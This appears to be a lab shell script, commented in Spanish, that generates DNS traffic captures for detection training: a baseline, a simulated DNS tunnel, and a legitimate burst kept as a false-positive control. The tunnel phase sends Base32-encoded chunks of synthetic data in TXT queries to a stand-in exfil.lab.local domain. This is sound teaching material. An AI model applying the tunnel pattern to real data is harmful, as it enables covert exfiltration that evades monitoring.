#!/bin/sh
# Caso 2: línea base DNS, túnel DNS didáctico y ráfaga legítima.
#
# Las tres fases usan el resolver del laboratorio (172.28.50.53) y dominios
# bajo lab.local. No hay consultas a Internet ni a dominios de terceros.
set -eu

DNS=172.28.50.53
CAP=/captures
OUT=/lab
IFACE=eth0
mkdir -p "$CAP" "$OUT"

stop_cap() {
    [ -n "${PID:-}" ] && kill "$PID" 2>/dev/null || true
    [ -n "${PID:-}" ] && wait "$PID" 2>/dev/null || true
    PID=
}
trap stop_cap EXIT

echo "[CU2] 1/3 línea base de resolución DNS"
tcpdump -i "$IFACE" -n -s 0 -w "$CAP/CU2_01_dns_baseline.pcap" 'udp port 53' >/dev/null 2>&1 &
PID=$!
sleep 1
python3 - <<'PY' > "$OUT/case2_baseline.txt" 2>&1
import random
import time

from scapy.all import DNS, DNSQR, IP, UDP, send

rng = random.Random(2026)
names = ["www.lab.local", "mail.lab.local", "api.lab.local",
         "cdn.lab.local", "portal.lab.local"]
for n in range(24):
    name = rng.choice(names)
    qtype = "AAAA" if n % 7 == 3 else ("TXT" if n % 11 == 5 else "A")
    send(IP(dst="172.28.50.53") / UDP(sport=rng.randrange(30000, 60000), dport=53) /
         DNS(rd=1, qd=DNSQR(qname=name, qtype=qtype)), verbose=False)
    print(f"consulta {n + 1:02d}: {name:<20} {qtype}")
    time.sleep(rng.uniform(0.12, 0.35))
PY
sleep 1
stop_cap

echo "[CU2] 2/3 túnel DNS didáctico (etiquetas Base32 de 50 caracteres)"
tcpdump -i "$IFACE" -n -s 0 -w "$CAP/CU2_02_dns_tunnel.pcap" 'udp port 53' >/dev/null 2>&1 &
PID=$!
sleep 1
python3 - <<'PY' > "$OUT/case2_tunnel.txt" 2>&1
import base64
import random
import time

from scapy.all import DNS, DNSQR, IP, UDP, send, sr1

# Carga sintética y aleatoria con semilla fija: NO son datos reales.
rng = random.Random(2026)
for n in range(80):
    chunk = base64.b32encode(bytes(rng.randrange(256) for _ in range(62))).decode().rstrip("=")
    name = f"{chunk[:50]}.{chunk[50:100]}.{n:03d}.exfil.lab.local"
    pkt = IP(dst="172.28.50.53") / UDP(sport=35000 + n, dport=53) / DNS(rd=1, qd=DNSQR(qname=name, qtype="TXT"))
    if n < 2:
        # Las dos primeras consultas esperan la respuesta para comprobar que
        # el canal de retorno (ACK corto) también existe.
        reply = sr1(pkt, timeout=2, verbose=False)
        ack = reply[DNS].an[0].rdata if reply and reply.haslayer(DNS) and reply[DNS].an else "-"
        print(f"consulta {n + 1:02d}: qname={len(name):3d} B  ACK={ack}")
    else:
        send(pkt, verbose=False)
        if n % 10 == 0:
            print(f"consulta {n + 1:02d}: qname={len(name):3d} B  etiqueta={chunk[:50]}")
    time.sleep(0.25)
print("total: 80 consultas TXT, 100 caracteres Base32 por consulta, 4,9 KB codificados")
PY
sleep 1
stop_cap

echo "[CU2] 3/3 ráfaga legítima de nombres cortos (control de falsos positivos)"
tcpdump -i "$IFACE" -n -s 0 -w "$CAP/CU2_03_dns_burst.pcap" 'udp port 53' >/dev/null 2>&1 &
PID=$!
sleep 1
python3 - <<'PY' > "$OUT/case2_burst.txt" 2>&1
import time

from scapy.all import DNS, DNSQR, IP, UDP, send

start = time.time()
for n in range(1, 61):
    name = f"host{n:03d}.lab.local"
    send(IP(dst="172.28.50.53") / UDP(sport=45000 + n, dport=53) /
         DNS(rd=1, qd=DNSQR(qname=name, qtype="A")), verbose=False)
    time.sleep(0.025)
print(f"60 consultas A en {time.time() - start:.2f} s ({60 / (time.time() - start):.0f} consultas/s)")
PY
sleep 1
stop_cap

echo "[CU2] evidencia de consulta y respuesta con dig"
{
    echo '$ dig @172.28.50.53 www.lab.local A +noall +answer'
    dig @172.28.50.53 www.lab.local A +noall +answer +time=2 +tries=1 || true
    echo ''
    Q=$(python3 -c "import base64,random; r=random.Random(7); q=base64.b32encode(bytes(r.randrange(256) for _ in range(37))).decode().rstrip('=').lower(); print(q[:30]+'.'+q[30:60]+'.exfil.lab.local')")
    echo "\$ dig @172.28.50.53 $Q TXT +noall +answer"
    dig @172.28.50.53 "$Q" TXT +noall +answer +time=2 +tries=1 || true
    echo ''
    echo '$ dig @172.28.50.53 big.lab.local TXT +noall +answer'
    dig @172.28.50.53 big.lab.local TXT +noall +answer +time=2 +tries=1 | cut -c1-96 || true
} | tee "$OUT/case2_dig.txt"

echo "[CU2] capturas listas:"
ls -l "$CAP"/CU2_*.pcap
